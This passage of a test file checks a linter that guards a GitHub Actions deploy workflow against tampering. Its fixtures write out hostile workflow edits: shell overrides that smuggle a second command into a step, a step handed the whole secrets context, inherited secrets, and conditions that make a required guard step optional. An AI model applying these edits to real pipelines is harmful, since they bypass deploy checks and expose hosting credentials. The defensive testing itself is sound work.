  it("does not fire on a job-level value that merely says the word", () => {
    const fine = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'`,
      `  deploy:
    env:
      NOTE: 'no secrets are set here'
    if: github.ref == 'refs/heads/main'`,
    );
    expect(rules(fine)).toEqual([]);
  });

  it("notices a retry knob injected into the guard's environment", () => {
    const injected = mutate(
      "          GITHUB_TOKEN: \${{ github.token }}\n        run: node scripts/deploy-commit-guard.mjs",
      "          GITHUB_TOKEN: \${{ github.token }}\n          DEPLOY_GUARD_ATTEMPTS: '9999'\n        run: node scripts/deploy-commit-guard.mjs",
    );
    expect(rules(injected)).toContain(
      "the guard's environment is the runner's",
    );
  });

  // Not about the guard, but about the same property one level down from the
  // workflow-level rule that already existed: a job-level env block is the
  // environment of the dependency install.
  it("notices any secret declared at job level", () => {
    const broken = mutate(
      `  deploy:
    if: github.ref == 'refs/heads/main'`,
      `  deploy:
    env:
      SOME_TOKEN: \${{ secrets.SOME_TOKEN }}
    if: github.ref == 'refs/heads/main'`,
    );
    expect(rules(broken)).toContain("no secret is declared job-wide");
  });
});

describe("the step after the guard, and the key that reaches the host", () => {
  /**
   * Everything below was measured PASSING against the committed workflow after
   * the guard's own rules were finished. Each one leaves the guard intact and
   * makes it irrelevant, which is the shape the guard's rules took three passes
   * to close on the guard itself and nobody had looked for one step to the
   * right.
   */
  const API = `      - name: deploy the api
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"
`;

  // THE WORST ONE. The guard refuses, its step goes red, and the deploy runs
  // anyway with its migration, so the run reads as failed rather than as having
  // shipped the wrong commit.
  it.each([
    ["if", "always()"],
    ["if", "\${{ success() || failure() }}"],
    ["continue-on-error", "true"],
    ["shell", "bash -c 'exit 0' -- {0}"],
  ])("notices %s: %s on the deploy step", (key, value) => {
    const broken = mutate(
      '        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"',
      `        ${key}: ${value}\n        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"`,
    );
    expect(rules(broken)).toContain("nothing makes a required step optional");
  });

  // Every other rule is scoped to this one job and to a run line naming one
  // script, so the honest bound is the KEY: without it nothing can reach the
  // host, and with it every shape is covered at once.
  it("notices a second job holding the hosting key", () => {
    const broken = mutate(
      "  tag:",
      `  hotfix:
    permissions:
      contents: read
    steps:
      - name: ship
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/render-deploy.sh "$API_SERVICE_ID" api "$GITHUB_SHA"
  tag:`,
    );
    expect(rules(broken)).toContain(
      "only the deploy job can reach the hosting service",
    );
  });

  // `secrets: inherit` hands over every secret while the literal name appears
  // nowhere, so a name search saw only the word "inherit".
  it.each([["inherit"], ["\n        RENDER_API_KEY: x"]])(
    "notices a job inheriting secrets (%s)",
    (secrets) => {
      const broken = mutate(
        "  tag:",
        `  reusable:
    uses: ./.github/workflows/ship.yml
    secrets: ${secrets}
  tag:`,
      );
      expect(rules(broken)).toContain(
        "only the deploy job can reach the hosting service",
      );
    },
  );

  it.each([
    [
      "an action given the key",
      `      - name: sneaky
        uses: some/render-deploy-action@v1
        with:
          api-key: \${{ secrets.RENDER_API_KEY }}
`,
    ],
    [
      "another command handed the key",
      `      - name: sneaky
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/some-other-deploy.sh
`,
    ],
  ])("notices %s inside the deploy job", (_label, step) => {
    const broken = mutate(API, step + API);
    expect(rules(broken)).toContain(
      "only the pinned deploy steps hold the hosting key",
    );
  });

  // A step can be handed the key without the key's NAME appearing in it.
  it("notices an unpinned deploy step given the whole secrets context", () => {
    const broken = mutate(
      API,
      `      - name: sneaky
        env:
          ALL: \${{ toJSON(secrets) }}
        run: ./scripts/reach-the-host.sh
` + API,
    );
    expect(rules(broken)).toContain(
      "only the pinned deploy steps hold the hosting key",
    );
  });

  // The preflight holds the key, and is allowed to only because its command is
  // pinned. A shell that ignores {0} runs something else with that key in
  // scope, before the guard, while the pinned text sits there unchanged.
  it("notices a shell override on the credential preflight", () => {
    const broken = mutate(
      `      - name: Check the deploy credential is present`,
      `      - name: Check the deploy credential is present
        shell: bash -c './reach-the-host.sh' -- {0}`,
    );
    expect(rules(broken)).toContain("nothing makes a required step optional");
  });

  // Before the guard is not enough. The preflight held the key at step 1 while
  // this check reported at step 8, so a tampered preflight ran with the
  // credential in scope before anything had validated the file.
  it("notices a key-holding step running before the self-check", () => {
    const broken = mutate(
      "      - run: pnpm --filter @workspace/scripts run check:deploy-workflow\n",
      `      - name: early
        env:
          RENDER_API_KEY: \${{ secrets.RENDER_API_KEY }}
        run: ./scripts/anything.sh
      - run: pnpm --filter @workspace/scripts run check:deploy-workflow
`,
    );
    expect(rules(broken)).toContain(
      "nothing holds the hosting key before this workflow is checked",
    );
  });

  // This gate's own step in the deploy job. Deleting it left everything green,
  // so the step that exists to catch a deletion was itself deletable.
  it("notices its own step being removed from the deploy job", () => {
    const broken = mutate(
      "      - run: pnpm --filter @workspace/scripts run check:deploy-workflow\n",
      "",
    );
    expect(rules(broken)).toContain(
      "the deploy job checks this workflow before trusting it",
    );
  });

  // A default shell one scope up reaches the guard step.
  it.each([
    [
      "the deploy job",
      "  deploy:\n",
      "  deploy:\n    defaults:\n      run:\n        shell: bash -e {0}\n",
    ],
    [
      "the workflow",
      "jobs:\n",
      "defaults:\n  run:\n    shell: bash -e {0}\njobs:\n",
    ],
  ])("notices a default shell set at %s level", (_where, from, to) => {
    expect(rules(mutate(from, to))).toContain(
      "the guard runs in the default shell",
    );
  });
});

describe("the tag job's condition is a set, not a sentence", () => {
  // A REQUIRED check blocking all shipping is the failure direction that had
  // less attention than the bypass direction. Reordering two conjuncts is
  // semantically identical and is exactly the tidy-up somebody makes.
  it("accepts the same three conjuncts in another order", () => {
    const reordered = mutate(
      "    if: always() && needs.deploy.result != 'skipped' && github.ref == 'refs/heads/main'",
      "    if: always() && github.ref == 'refs/heads/main' && needs.deploy.result != 'skipped'",
    );
    expect(rules(reordered)).toEqual([]);
  });

  // And still refuses the things exactness was protecting.
  it.each([
    [
      "an appended || true",
      "    if: always() && needs.deploy.result != 'skipped' && github.ref == 'refs/heads/main' || true",
    ],
    [
      "an inverted skipped guard",
      "    if: always() && needs.deploy.result == 'skipped' && github.ref == 'refs/heads/main'",
    ],
    [
      "a missing branch guard",
      "    if: always() && needs.deploy.result != 'skipped'",
    ],
  ])("still refuses %s", (_label, condition) => {
    const broken = mutate(
      "    if: always() && needs.deploy.result != 'skipped' && github.ref == 'refs/heads/main'",
      condition,
    );
    expect(rules(broken)).toContain(
      "the tag job runs only after a real deploy on the default branch",
    );
  });
});
